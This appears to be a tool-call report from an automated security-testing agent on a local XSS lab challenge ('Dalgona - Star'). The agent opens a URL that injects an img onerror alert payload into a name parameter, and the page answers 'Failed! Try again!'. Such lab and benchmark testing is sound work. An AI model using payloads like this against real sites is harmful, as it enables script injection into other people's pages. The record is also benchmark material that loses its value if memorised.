# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Call ID**: 3N56S96ORQd7NenP4xfThIAlzWV
- **Identifier**: browser_open_img_then_anchor

## Parameters

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
runtime_id: f7691e35-b98a-46c5-b4e6-bfaa5e70331b
session: xss-verify
timeout: 30
url: http://127.0.0.1:33079/page?name=<img/src=x/onerror=alert('XSS')><a href=page>n</a>
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "open",
  "operation_status": "completed",
  "retryable": false,
  "session": "xss-verify"
}

OBSERVATIONS:
[info] browser opened, session=xss-verify, headless=true, exePath=
[info] navigated to http://127.0.0.1:33079/page?name=<img/src=x/onerror=alert('XSS')><a href=page>n</a>
[info] page opened and snapshot taken (19 nodes, 1 refs):
- RootWebArea "Dalgona - Star"
  - article
    - generic
      - image
      - generic
        - image "Fail"
        - LineBreak "\n"
          - InlineTextBox
        - StaticText "Failed! Try again!"
          - InlineTextBox
      - textbox "Enter your name..." [ref=e1]
      - StaticText "n"
        - InlineTextBox

[info] ===== PAGE RECON (one-shot summary) =====
{
  "title": "Dalgona - Star",
  "url": "http://127.0.0.1:33079/page?name=%3Cimg/src=x/onerror=alert(%27XSS%27)%3E%3Ca%20href=page%3En%3C/a%3E",
  "httpStatus": "(rendered; no raw HTTP status in browser)",
  "htmlSize": 922,
  "comments": [],
  "forms": [
    {
      "action": "http://127.0.0.1:33079/page?name=%3Cimg/src=x/onerror=alert(%27XSS%27)%3E%3Ca%20href=page%3En%3C/a%3E",
      "method": "GET",
      "fields": [
        {
          "tag": "input",
          "type": "text",
          "name": "name",
          "id": "",
          "placeholder": "Enter your name..."
        }
      ]
    }
  ],
  "links": [],
  "scripts": [],
  "metaTags": [],
  "textPreview": "Failed! Try again! n"
}
===== END RECON =====
[info] TIP: This recon already contains title/url/forms/links/comments/text. Decide your next action from it; do NOT call op=get for html/text unless you need the full raw body.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-102823_pid1416139/aispace/1_session_20261206_2f709/task_plan-task66397bab-29d2-488d-bcd9-814a916b8851_xss_执行验证/tool_calls/24_use_browser_browser_open_img_then_anchor/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-102823_pid1416139/aispace/1_session_20261206_2f709/task_plan-task66397bab-29d2-488d-bcd9-814a916b8851_xss_执行验证/tool_calls/24_use_browser_browser_open_img_then_anchor/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-102823_pid1416139/aispace/1_session_20261206_2f709/task_plan-task66397bab-29d2-488d-bcd9-814a916b8851_xss_执行验证/tool_calls/24_use_browser_browser_open_img_then_anchor/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-102823_pid1416139/aispace/1_session_20261206_2f709/task_plan-task66397bab-29d2-488d-bcd9-814a916b8851_xss_执行验证/tool_calls/24_use_browser_browser_open_img_then_anchor/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-102823_pid1416139/aispace/1_session_20261206_2f709/task_plan-task66397bab-29d2-488d-bcd9-814a916b8851_xss_执行验证/tool_calls/24_use_browser_browser_open_img_then_anchor/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-102823_pid1416139/aispace/1_session_20261206_2f709/task_plan-task66397bab-29d2-488d-bcd9-814a916b8851_xss_执行验证/tool_calls/24_use_browser_browser_open_img_then_anchor/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-102823_pid1416139/aispace/1_session_20261206_2f709/task_plan-task66397bab-29d2-488d-bcd9-814a916b8851_xss_执行验证/tool_calls/24_use_browser_browser_open_img_then_anchor/manifest.json)
